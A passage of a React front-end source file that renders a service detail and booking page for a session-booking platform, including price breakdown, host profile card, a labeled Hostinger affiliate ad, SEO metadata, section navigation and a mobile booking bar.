                    className="text-gray-400 hover:text-gray-600 transition-colors">
                    <svg className="w-3.5 h-3.5" fill="none" stroke="currentColor" strokeWidth={1.8} viewBox="0 0 24 24">
                      <circle cx="12" cy="12" r="9"/><path strokeLinecap="round" d="M12 16v-4M12 8.5h.01"/>
                    </svg>
                  </button>
                  {feeTipOpen && (
                    <>
                      <button type="button" aria-hidden tabIndex={-1}
                        className="fixed inset-0 z-10 cursor-default" onClick={() => setFeeTipOpen(false)}/>
                      <div className="absolute z-20 left-0 top-full mt-2 w-64 rounded-xl border border-gray-200 bg-white text-gray-700 text-xs leading-relaxed p-3.5 shadow-xl">
                        <span className="absolute -top-1.5 left-6 w-3 h-3 rotate-45 border-l border-t border-gray-200 bg-white"/>
                        <p className="mb-2 font-semibold text-gray-900">Price breakdown</p>
                        <div className="space-y-1.5">
                          <div className="flex items-center justify-between">
                            <span>Service price</span><span className="font-medium text-gray-900">₹{service.price}</span>
                          </div>
                          <div className="flex items-center justify-between">
                            <span>Platform fee</span><span className="font-medium text-gray-900">₹{platformFee}</span>
                          </div>
                          <div className="flex items-center justify-between">
                            <span>Tax (GST)</span><span className="font-medium text-gray-900">₹{tax}</span>
                          </div>
                          <div className="mt-1.5 flex items-center justify-between border-t border-gray-100 pt-1.5">
                            <span className="font-semibold text-gray-900">Total</span>
                            <span className="font-bold text-gray-900">₹{total.toFixed(2)}</span>
                          </div>
                        </div>
                      </div>
                    </>
                  )}
                </p>
              )}
            </>
          )}
        </div>

        {/* Primary CTA */}
        {/* Brand maroon via Tailwind utilities (unlayered) — the .cta-press class
            lives in @layer legacy and loses to Tailwind preflight, so relying on
            it alone rendered a transparent, off-brand button here. */}
        <button onClick={onBookNow}
          className="mt-4 w-full rounded-full bg-maroon py-3.5 text-sm font-bold text-white transition-colors hover:bg-maroon-dark">
          Book a Slot
        </button>

        {/* Guest policies agreement — directly under the CTA */}
        <p className="mt-3 text-[11px] text-gray-400 leading-relaxed">
          By proceeding, you agree to our{' '}
          <Link to="/terms" className="underline hover:text-gray-600 transition-colors">Guest Policies</Link>.
        </p>

        {/* Trust indicators */}
        <ul className="mt-5 pt-5 border-t border-gray-100 space-y-3 leading-5">
          {TRUST_SIGNALS.map(({ key, label, path }) => (
            <li key={key} className="flex items-start gap-2.5 text-xs text-gray-600">
              <svg className="w-4 h-4 flex-shrink-0 text-green-500 mt-0.5" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d={path}/>
              </svg>
              <span>{label}</span>
            </li>
          ))}

          {/* Social proof — real all-time bookings, not a fabricated count */}
          {service.total_bookings > 0 && (
            <li className="flex items-start gap-2.5 text-xs text-gray-600">
              <svg className="w-4 h-4 flex-shrink-0 text-maroon mt-0.5" fill="none" stroke="currentColor" strokeWidth={2} viewBox="0 0 24 24">
                <path strokeLinecap="round" strokeLinejoin="round" d="M17 20h5v-2a3 3 0 00-5.356-1.857M17 20H7m10 0v-2c0-.656-.126-1.283-.356-1.857M7 20H2v-2a3 3 0 015.356-1.857M7 20v-2c0-.656.126-1.283.356-1.857m0 0a5.002 5.002 0 019.288 0M15 7a3 3 0 11-6 0 3 3 0 016 0z"/>
              </svg>
              <span><strong className="text-gray-800">{service.total_bookings}</strong> {service.total_bookings === 1 ? 'session' : 'sessions'} booked</span>
            </li>
          )}

          {/* Safety: venue advice applies to in-person only (meeting_mode 'offline'); unknown mode hides it */}
          {service.meeting_mode === 'offline' && (
          <li className="flex items-start gap-2.5 text-xs text-gray-600">
            <svg className="w-4 h-4 flex-shrink-0 text-green-500 mt-0.5" fill="none" stroke="currentColor" strokeWidth={2} viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" d="M9 12l2 2 4-4m5.618-4.016A11.955 11.955 0 0112 2.944a11.955 11.955 0 01-8.618 3.04A12.02 12.02 0 003 9c0 5.591 3.824 10.29 9 11.622 5.176-1.332 9-6.03 9-11.622 0-1.042-.133-2.052-.382-3.016z"/>
            </svg>
            <span>Follow safety measures advised at the venue</span>
          </li>
          )}
        </ul>
      </div>
    </div>
  );
};

// ─── Hostinger affiliate slot — "your own domain" offer, full Hostinger purple ──
const HOSTINGER_URL = 'https://www.hostinger.com/in?REFERRALCODE=meeticulous';
const HostingerCard = () => (
  <a href={HOSTINGER_URL} target="_blank" rel="noreferrer sponsored"
    className="relative flex items-center gap-3 overflow-hidden rounded-2xl px-3.5 py-2.5 no-underline"
    style={{ background: '#673DE6' }}>
    <span className="absolute right-2.5 top-1.5 text-[10px] text-white/70">Ad</span>
    <span className="flex h-9 w-9 flex-shrink-0 items-center justify-center rounded-[11px] bg-white text-[20px] font-black" style={{ color: '#673DE6' }}>H</span>
    <span className="min-w-0 flex-1">
      <span className="block text-[13px] font-black leading-tight text-white">Buy yourname.com for ₹1</span>
      <span className="block text-[11px] text-white/80">Domain + hosting on Hostinger →</span>
    </span>
  </a>
);

// ─── Profile Card (creator summary — sits below the booking card) ─────────────
// Premium, vertical layout distinct from the HostTab. Excludes bio.
const ProfileCard = ({ vendor, rating, reviewCount, bookings }) => {
  const [btnHover, setBtnHover] = useState(false);
  if (!vendor?.name) return null;

  const expertise = [vendor.profession, vendor.tagline]
    .filter(Boolean)
    .filter((v, i, a) => a.indexOf(v) === i);

  const accent = 'var(--profile-accent, #960D32)';

  return (
    <div className="bg-white border border-gray-200 rounded-2xl shadow-sm overflow-hidden">
      <div className="px-5 pb-5 pt-5 text-center">
        {/* Photo — centered */}
        <div className="flex justify-center mb-3">
          <div className="w-20 h-20 rounded-2xl border-[3px] border-white shadow-sm overflow-hidden bg-white">
            {vendor.profile_image
              ? <img src={vendor.profile_image} alt={[vendor.name, vendor.profession].filter(Boolean).join(', ')} className="w-full h-full object-cover"/>
              : <div className="w-full h-full flex items-center justify-center text-2xl font-bold"
                  style={{ background: `color-mix(in srgb, ${accent} 12%, white)`, color: accent }}>
                  {vendor.name.charAt(0).toUpperCase()}
                </div>}
          </div>
        </div>

        {/* Name + verified — centered */}
        <div className="flex items-center justify-center gap-1.5">
          <h3 className="text-base font-bold text-gray-900">{vendor.name}</h3>
          {vendor.is_verified && (
            <svg className="w-4 h-4 flex-shrink-0 text-green-500" fill="currentColor" viewBox="0 0 24 24">
              <path d="M9 12l2 2 4-4m6 2a9 9 0 11-18 0 9 9 0 0118 0z"/>
            </svg>
          )}
        </div>

        {/* Profession — plain text, no badge */}
        {expertise.length > 0 && (
          <p className="text-sm text-gray-500 mt-1">{expertise.join(' · ')}</p>
        )}

        {/* Inline stats: rating · bookings */}
        {(rating > 0 || bookings > 0) && (
          <div className="flex items-center justify-center flex-wrap gap-x-4 gap-y-1 mt-3 text-sm">
            {rating > 0 && (
              <span className="flex items-center gap-1 text-gray-700">
                <svg className="w-4 h-4 text-amber-400" fill="currentColor" viewBox="0 0 20 20"><path d="M9.049 2.927c.3-.921 1.603-.921 1.902 0l1.07 3.292a1 1 0 00.95.69h3.462c.969 0 1.371 1.24.588 1.81l-2.8 2.034a1 1 0 00-.364 1.118l1.07 3.292c.3.921-.755 1.688-1.54 1.118l-2.8-2.034a1 1 0 00-1.175 0l-2.8 2.034c-.784.57-1.838-.197-1.539-1.118l1.07-3.292a1 1 0 00-.364-1.118L2.98 8.72c-.783-.57-.38-1.81.588-1.81h3.461a1 1 0 00.951-.69l1.07-3.292z"/></svg>
                <strong className="font-semibold text-gray-900">{rating.toFixed(1)}</strong>
                <span className="text-gray-400">({reviewCount})</span>
              </span>
            )}
            {bookings > 0 && (
              <span className="flex items-center gap-1 text-gray-700">
                <svg className="w-4 h-4 text-gray-400" fill="none" stroke="currentColor" strokeWidth={1.8} viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" d="M17 20h5v-2a3 3 0 00-5.356-1.857M17 20H7m10 0v-2c0-.656-.126-1.283-.356-1.857M7 20H2v-2a3 3 0 015.356-1.857M7 20v-2c0-.656.126-1.283.356-1.857m0 0a5.002 5.002 0 019.288 0M15 7a3 3 0 11-6 0 3 3 0 016 0z"/></svg>
                <strong className="font-semibold text-gray-900">{bookings}</strong>
                <span className="text-gray-400">booked</span>
              </span>
            )}
          </div>
        )}

        {/* View full profile — white→brand on hover, no underline */}
        {vendor.username && (
          <Link to={`/${vendor.username}`}
            onMouseEnter={() => setBtnHover(true)} onMouseLeave={() => setBtnHover(false)}
            className="btn btn--outline mt-5 w-full inline-flex items-center justify-center gap-1.5 py-2.5 text-sm font-semibold no-underline transition-colors"
            style={{
              background: btnHover ? accent : '#ffffff',
              color: btnHover ? '#ffffff' : accent,
            }}>
            View full profile
            <svg className="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M9 5l7 7-7 7"/></svg>
          </Link>
        )}
      </div>
    </div>
  );
};

// ─── Main Component ───────────────────────────────────────────────────────────

export default function ServiceDetail() {
  const { profileSlug, serviceSlug } = useParams();
  const navigate  = useNavigate();
  // Build-time copy baked into the prerendered HTML → real content on the first
  // frame; the fetch below refreshes it (slots are never baked — always live).
  const seedPath = `/services/public/${profileSlug}/${serviceSlug}`;
  const [data, setData]     = useState(() => prerendered(seedPath) || null);
  const [loading, setLoading] = useState(() => !prerendered(seedPath));
  const [error, setError]   = useState('');
  // Not-found state gets the stripped minimal footer, header kept.
  useMinimalFooter(!loading && (!!error || !data));
  useServiceChrome(loading || (!error && !!data));
  const [activeSection, setActiveSection] = useState('');

  // Desktop sidebar polish: collapse the booking-card thumbnail once the reader
  // scrolls past the hero (IntersectionObserver — no scroll handler), and honour
  // reduced-motion by skipping the collapse transition.
  const heroEndRef = useRef(null);
  const [heroInView, setHeroInView] = useState(true);
  const [motionOK, setMotionOK] = useState(true);

  useEffect(() => {
    if (!data) return;
    const onScroll = () => {
      const scrollPct = window.scrollY / (document.documentElement.scrollHeight - window.innerHeight);
      setHeroInView(scrollPct < 0.05);
    };
    onScroll();
    window.addEventListener('scroll', onScroll, { passive: true });
    return () => window.removeEventListener('scroll', onScroll);
  }, [data]);

  useEffect(() => {
    if (typeof window === 'undefined' || !window.matchMedia) return;
    const mq = window.matchMedia('(prefers-reduced-motion: reduce)');
    const update = () => setMotionOK(!mq.matches);
    update();
    mq.addEventListener?.('change', update);
    return () => mq.removeEventListener?.('change', update);
  }, []);

  // Scrollspy — highlight the section-nav link for whatever section is in view.
  useEffect(() => {
    const els = document.querySelectorAll('[data-section]');
    if (!els.length) return;
    const obs = new IntersectionObserver((entries) => {
      entries.forEach(e => { if (e.isIntersecting) setActiveSection(e.target.id); });
    }, { rootMargin: '-72px 0px -62% 0px', threshold: 0 });
    els.forEach(el => obs.observe(el));
    return () => obs.disconnect();
  }, [data, loading]);

  useEffect(() => {
    let alive = true;
    setError('');
    const applyTheme = (v) => applyProfileTheme(
      document.documentElement,
      isValidHex(v?.theme_color) ? v.theme_color : DEFAULT_THEME_COLOR,
    );
    const baked = prerendered(`/services/public/${profileSlug}/${serviceSlug}`);
    if (baked) { setData(baked); setLoading(false); applyTheme(baked.vendor); } else setLoading(true);
    // Only a real 404 means the service is gone → the noindex ErrorPage is correct.
    // Any OTHER failure (network/timeout, 5xx, or a 429/403 from an edge rate-limit
    // or IP guard) is transient: retry with a short backoff, then fall to the
    // non-noindex 'transient' state so a JS-rendering crawler that hit a transient
    // API failure doesn't noindex this live, prerendered page. See TransientError.
    const load = (attempt = 0) => {
      svcGetPublicByProfile(profileSlug, serviceSlug)
        .then(r => {
          if (!alive) return;
          setData(r.data);
          // Per-host theme → CSS vars consumed by the Book Slot CTAs
          const v = r.data?.vendor;
          applyProfileTheme(
            document.documentElement,
            isValidHex(v?.theme_color) ? v.theme_color : DEFAULT_THEME_COLOR,
          );
          // SEO (title/description/robots/canonical/OG/JSON-LD) is rendered
          // declaratively via <Seo> below, from the admin-managed fields.
          setLoading(false);
        })
        .catch((err) => {
          if (!alive) return;
          if (isNotFoundError(err)) { setError('notfound'); setLoading(false); return; }
          if (attempt < 2) { setTimeout(() => { if (alive) load(attempt + 1); }, 800 * (attempt + 1)); return; }
          if (!baked) setError('transient'); // baked copy stays on a transient failure
          setLoading(false);
        });
    };
    load();
    return () => { alive = false; };
  }, [profileSlug, serviceSlug]);

  if (loading) return (
    <div className="min-h-screen flex items-center justify-center">
      <div className="text-center text-gray-400">
        <div className="mb-2 flex justify-center"><PetalSpinner size={40} /></div>
        Loading…
      </div>
    </div>
  );

  // A transient failure must NOT noindex a live, prerendered service page — use the
  // non-noindex fallback. A genuinely gone service (404, or an empty payload) still
  // renders the branded noindex ErrorPage, avoiding the thin-200 "soft 404".
  if (error === 'transient') return <TransientError message="This service didn’t load. Please try again." />;
  // A 404 may just be an OLD username: RenamedHostRedirect sends /old/<service>
  // to /new/<service>, else shows the real 404.
  if (error === 'notfound') return <RenamedHostRedirect username={profileSlug}><ErrorPage code={404} /></RenamedHostRedirect>;
  if (!data) return <ErrorPage code={404} />;

  const { service, vendor, totalServices, totalBookings, reviews, avgRating, ratingBreakdown, bookingFee, bookingFeeBreakdown, moreServices } = data;

  const handleBookNow = () => {
    // Navigate to /:profileSlug/booking/:serviceSlug
    const pSlug = vendor?.username || profileSlug;
    if (pSlug && service?.slug) {
      navigate(`/${pSlug}/booking/${service.slug}`);
    }
  };

  // Host-authored FAQ wins; otherwise a data-derived templated FAQ so the page (and
  // its FAQPage schema) always carries real, extractable Q&A. Same rule server-side
  // (prerenderController + pageContentModel) so bot HTML matches what guests see.
  const faqs = (Array.isArray(service.faqs) && service.faqs.length)
    ? service.faqs
    : serviceFaqs({ service, vendor });
  const hasFAQs = faqs.length > 0;
  const hasDeliverables = (service.included_items?.length || 0) + (service.excluded_items?.length || 0) > 0;

  // Hero trust signals (derived from existing data — no schema change)
  // Real visible reviews only. services.rating / total_reviews are written by seed
  // scripts alone (nothing maintains them), so falling back to them put seeded stars
  // into the page and its aggregateRating JSON-LD (search readiness P0, 2026-12-10).
  const rating      = (reviews?.length && avgRating) || 0;
  const reviewCount = reviews?.length || 0;
  const bookings    = service.total_bookings || 0;
  // Bestseller heuristic: proven volume + high rating
  const isBestseller = bookings >= 10 && rating >= 4.5;
  // Hero eyebrow — "Category · 1:1 Session"
  const eyebrow = [service.category_label, TYPE_LABEL[service.type]].filter(Boolean).join(' · ');

  // Admin-managed SEO → head tags + Service JSON-LD (canonical derived from URL).
  const seo = resolveServiceSeo({ service, vendor, siteUrl: SEO_SITE });
  const jsonLd = [serviceGraphJsonLd({
    service, vendor, siteUrl: SEO_SITE, avgRating: rating, reviewCount,
    faqs: faqs.length ? faqs.map(f => ({ q: f.question, a: f.answer })) : [],
  })];

  // Scrolling sections (replaces tabs). Optional sections appear only when they
  // carry content, so no empty section/nav item is ever shown.
  const sections = [
    { id: 'overview', label: 'Overview', heading: `Overview about ${service.title}`,
      node: <OverviewTab html={service.long_description || service.description} /> },
    hasDeliverables && { id: 'deliverables', label: 'Deliverables', heading: 'Deliverables',
      node: <DeliverablesTab included={service.included_items} excluded={service.excluded_items} /> },
    { id: 'host', label: 'Host', heading: 'Host',
      node: (
        <>
          <HostTab vendor={vendor} totalServices={totalServices} totalBookings={totalBookings} rating={rating} reviewCount={reviewCount} onBook={handleBookNow} />
          <AvailableSlotsPreview hostId={vendor?.id} serviceId={service.id} onViewAll={handleBookNow} />
          {vendor?.username && moreServices?.length > 0 && <MoreFromHost vendor={vendor} services={moreServices} />}
        </>
      ) },
    hasFAQs && { id: 'faq', label: 'FAQ', count: faqs.length, heading: `Questions about ${service.title}`,
      node: <FAQTab faqs={faqs} /> },
    service.important_note && { id: 'notes', label: 'Important Notes', heading: 'Important Notes',
      node: <ImportantNotes text={service.important_note} /> },
    { id: 'reviews', label: 'Reviews', count: reviews?.length || 0, heading: 'Reviews',
      node: <ReviewsTab reviews={reviews} avgRating={avgRating} ratingBreakdown={ratingBreakdown} /> },
  ].filter(Boolean);

  // Smooth-scroll to a section, offsetting the sticky section nav.
  const scrollToSection = (id) => {
    const el = document.getElementById(id);
    if (!el) return;
    const top = el.getBoundingClientRect().top + window.scrollY - 72;
    window.scrollTo({ top, behavior: motionOK ? 'smooth' : 'auto' });
    setActiveSection(id);
  };

  return (
    <div className="min-h-screen bg-canvas relative">
      <Seo {...seo} jsonLd={jsonLd} />
      {/* ── Above-the-fold backdrop — flat brand-maroon field with a tone-on-tone
           slot pattern (open = marigold, booked = maroon + pink dot) and one ee
           thread bleeding off the bottom-right. Host theme colour stays off the
           hero; it paints CTAs/badges only. ── */}
      <div aria-hidden data-bg-band
        className="pointer-events-none absolute inset-x-0 top-0 h-[34rem] sm:h-[30rem] overflow-hidden z-[1] bg-maroon">

        {/* ── Slot pattern — right-biased booking-slot pills, faded ── */}
        <svg className="absolute inset-0 h-full w-full opacity-60" viewBox="0 0 1200 520"
          preserveAspectRatio="xMaxYMid slice" fill="none">
          <defs>
            <linearGradient id="slot-fade" x1="0" y1="0" x2="0" y2="1">
              <stop offset="0%" stopColor="#fff" stopOpacity="1"/>
              <stop offset="70%" stopColor="#fff" stopOpacity="0.35"/>
              <stop offset="100%" stopColor="#fff" stopOpacity="0"/>
            </linearGradient>
            <mask id="slot-mask"><rect width="1200" height="520" fill="url(#slot-fade)"/></mask>
          </defs>
          <g mask="url(#slot-mask)">
            <rect x="760" y="56" width="150" height="46" rx="20" fill="none" stroke="var(--mt-pink)" strokeWidth="1.5" opacity="0.5"/>
            <rect x="936" y="56" width="110" height="46" rx="20" fill="none" stroke="var(--mt-pink)" strokeWidth="1.5" opacity="0.32"/>
            <rect x="820" y="128" width="130" height="46" rx="20" fill="none" stroke="var(--mt-marigold)" strokeWidth="1.5" opacity="0.6"/>
            <rect x="978" y="128" width="92" height="46" rx="20" fill="var(--mt-maroon-dark)"/>
            <circle cx="998" cy="151" r="4" fill="var(--mt-pink)"/>
            <rect x="700" y="200" width="118" height="46" rx="20" fill="none" stroke="var(--mt-pink)" strokeWidth="1.5" opacity="0.3"/>
            <rect x="846" y="200" width="150" height="46" rx="20" fill="none" stroke="var(--mt-pink)" strokeWidth="1.5" opacity="0.42"/>
            <rect x="1024" y="200" width="88" height="46" rx="20" fill="none" stroke="var(--mt-marigold)" strokeWidth="1.5" opacity="0.5"/>
            <rect x="768" y="272" width="112" height="46" rx="20" fill="none" stroke="var(--mt-pink)" strokeWidth="1.5" opacity="0.24"/>
            <rect x="908" y="272" width="146" height="46" rx="20" fill="var(--mt-maroon-dark)"/>
            <circle cx="928" cy="295" r="4" fill="var(--mt-pink)"/>
          </g>
        </svg>

        {/* ── ee thread — one per layout, bleeding off the bottom-right, behind content ── */}
        <img src="/brand/ds/02-ee/mt-ee-pink.svg" alt="" aria-hidden
          className="absolute bottom-0 right-0 w-[320px] max-w-[55%] translate-x-6 translate-y-6 opacity-20"/>
      </div>

      {/* ── HERO + Content — single container so sidebar starts under h1 ── */}
      <div className="app-container pb-28 lg:pb-8 relative z-10" style={{ paddingTop: 44 }}>
        {/* Breadcrumb */}
        <nav className="mb-4 text-xs text-white/50 font-medium" aria-label="Breadcrumb">
          <Link to="/" className="hover:text-white transition-colors">home</Link>
          <span className="mx-1">/</span>
          {vendor?.username && (
            <>
              <Link to={`/${vendor.username}`} className="hover:text-white transition-colors">{vendor.username}</Link>
              <span className="mx-1">/</span>
            </>
          )}
          <span className="text-white/70 max-w-[120px] sm:max-w-[200px] truncate inline-block align-bottom">{service.slug || 'service'}</span>
        </nav>

        <div className="flex flex-col lg:flex-row gap-8">
          {/* ── LEFT: Hero + tabs ── */}
          <div className="flex-1 min-w-0">
            <section className="relative pb-6">

              {isBestseller && (
                <span className="mb-3 inline-flex items-center gap-1.5 rounded-full bg-pink px-3 py-1 text-xs font-bold text-maroon-dark">
                  <svg className="w-3.5 h-3.5" fill="currentColor" viewBox="0 0 20 20"><path d="M9.049 2.927c.3-.921 1.603-.921 1.902 0l1.07 3.292a1 1 0 00.95.69h3.462c.969 0 1.371 1.24.588 1.81l-2.8 2.034a1 1 0 00-.364 1.118l1.07 3.292c.3.921-.755 1.688-1.54 1.118l-2.8-2.034a1 1 0 00-1.175 0l-2.8 2.034c-.784.57-1.838-.197-1.539-1.118l1.07-3.292a1 1 0 00-.364-1.118L2.98 8.72c-.783-.57-.38-1.81.588-1.81h3.461a1 1 0 00.951-.69l1.07-3.292z"/></svg>
                  Bestseller
                </span>
              )}

              {/* Eyebrow */}
              {eyebrow && (
                <p className="mb-3 text-xs font-semibold uppercase tracking-[0.12em] text-white/60">{eyebrow}</p>
              )}

              {/* Title — 110% of content column width */}
              <h1 className="text-4xl sm:text-5xl font-black text-white mb-4 leading-[1.1] tracking-tight" style={{ maxWidth: '110%' }}>
                {service.title}
              </h1>

              {/* Short description — 90% width */}
              {/* Skipped when it only repeats the title (G-3). */}
              {serviceSummary({ title: service.title, short_description: service.short_description }) && (
                <p className="text-base sm:text-lg text-white/80 mb-6 leading-relaxed" style={{ maxWidth: '90%' }}>{service.short_description}</p>
              )}

              {/* Meta — clock | meet/in-person | hosted by — single horizontal line + Important Notes pill */}
              <div className="flex flex-wrap items-center gap-x-4 gap-y-2 text-sm text-white/90">
                <span className="flex items-center gap-1.5">
                  <svg className="w-4 h-4 text-white/60" fill="none" stroke="currentColor" strokeWidth={1.8} viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/><path d="M12 6v6l4 2"/></svg>
                  {fmtDuration(service.duration)}
                </span>
                <span className="text-white/30">|</span>
                <span className="flex items-center gap-1.5">
                  {service.meeting_mode === 'offline'
                    ? <><svg className="w-4 h-4 text-white/60" fill="none" stroke="currentColor" strokeWidth={1.8} viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" d="M17.657 16.657L13.414 20.9a2 2 0 01-2.828 0l-4.243-4.243a8 8 0 1111.314 0z"/><circle cx="12" cy="11" r="2.5"/></svg>In-person</>
                    : <><svg className="w-4 h-4 text-white/60" fill="none" stroke="currentColor" strokeWidth={1.8} viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" d="M15 10l4.553-2.276A1 1 0 0121 8.618v6.764a1 1 0 01-1.447.894L15 14M5 18h8a2 2 0 002-2V8a2 2 0 00-2-2H5a2 2 0 00-2 2v8a2 2 0 002 2z"/></svg>Google Meet</>}
                </span>
                {vendor?.name && (
                  <>
                    <span className="text-white/30">|</span>
                    <span className="flex items-center gap-1.5">
                      <span>Hosted by</span>
                      {vendor.profile_image && (
                        <img src={vendor.profile_image} alt={vendor.name} className="w-[23px] h-[23px] rounded-full object-cover ring-1 ring-primary" />
                      )}
                      <Link to={`/${vendor.username}`} className="font-semibold text-white hover:text-pink transition-colors underline decoration-white/50 hover:decoration-white underline-offset-2">
                        {vendor.name}
                      </Link>
                    </span>
                  </>
                )}
              </div>
              {/* Sentinel — when this scrolls out of view, sidebar thumbnail collapses */}
              <div ref={heroEndRef} className="h-px" aria-hidden />
            </section>

            {/* Sections — sticky scrollspy nav + stacked panels (replaces tabs) */}
            <div className="bg-white border border-gray-200 rounded-2xl shadow-sm">
              {/* No overflow-hidden on this wrapper — it confines position:sticky to
                  the card box, which stops the nav from sticking. The sections
                  container below keeps the bottom rounding clipped instead. */}
              <nav className="sticky top-14 z-20 flex gap-1 overflow-x-auto rounded-t-2xl border-b border-gray-100 bg-white px-2 scrollbar-hide" aria-label="Sections">
                {sections.map(s => (
                  <a key={s.id} href={`#${s.id}`}
                    onClick={(e) => { e.preventDefault(); scrollToSection(s.id); }}
                    className={`whitespace-nowrap flex-shrink-0 border-b-2 px-4 py-3.5 text-sm font-medium transition-colors ${activeSection === s.id ? 'border-primary text-primary' : 'border-transparent text-gray-500 hover:text-gray-800'}`}>
                    {s.label}
                    {s.count > 0 && <span className="ml-1.5 rounded-full bg-blush px-1.5 py-0.5 text-xs text-maroon">{s.count}</span>}
                  </a>
                ))}
              </nav>
              <div className="divide-y divide-gray-100 overflow-hidden rounded-b-2xl">
                {sections.map(s => (
                  <section key={s.id} id={s.id} data-section className="scroll-mt-28 p-6">
                    <h2 className="mb-4 text-base font-bold text-gray-900">{s.heading}</h2>
                    {s.node}
                  </section>
                ))}
              </div>
            </div>
          </div>

          {/* ── RIGHT: Sticky sidebar ── */}
          <div className="hidden lg:block lg:w-[320px] flex-shrink-0">
            <div className="sticky top-20 flex flex-col gap-5">
              <BookingCard service={service} onBookNow={handleBookNow} bookingFee={bookingFee} bookingFeeBreakdown={bookingFeeBreakdown} compact={!heroInView} motionOK={motionOK}/>
              <ProfileCard vendor={vendor} rating={rating} reviewCount={reviewCount} bookings={bookings}/>
              <HostingerCard/>
            </div>
          </div>
        </div>
        <PoweredByMeeticulous />
      </div>

      {/* ── Mobile: sticky bottom CTA bar ── */}
      <div className="lg:hidden fixed bottom-0 inset-x-0 z-40 flex items-center gap-3 bg-white border-t border-gray-200 shadow-[0_-4px_20px_rgba(0,0,0,0.06)] px-4 py-3 pb-[calc(0.75rem+env(safe-area-inset-bottom))]">
        <div className="relative flex-1 min-w-0">
          {service.price_on_request === true ? (
            <div className="text-base font-black text-gray-900 leading-none">Price on request</div>
          ) : service.price === 0 ? (
            <div className="text-xl font-black text-gray-900 leading-none">Free</div>
          ) : (
            <>
              <div className="flex items-baseline gap-1.5">
                <span className="text-xl font-black text-gray-900 leading-none">₹{service.price}</span>
              </div>
              {bookingFee > 0 && (
                <p className="text-[11px] text-gray-500 mt-0.5">+ ₹{bookingFee} Platform Fee (incl. GST)</p>
              )}
            </>
          )}
        </div>
        <button onClick={handleBookNow}
          className="flex-shrink-0 inline-flex items-center gap-2 rounded-full bg-maroon px-6 py-3 text-sm font-bold text-white transition-colors hover:bg-maroon-dark">
          Book a Slot
          <svg className="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M13 7l5 5m0 0l-5 5m5-5H6"/></svg>
        </button>
      </div>
    </div>
  );
}
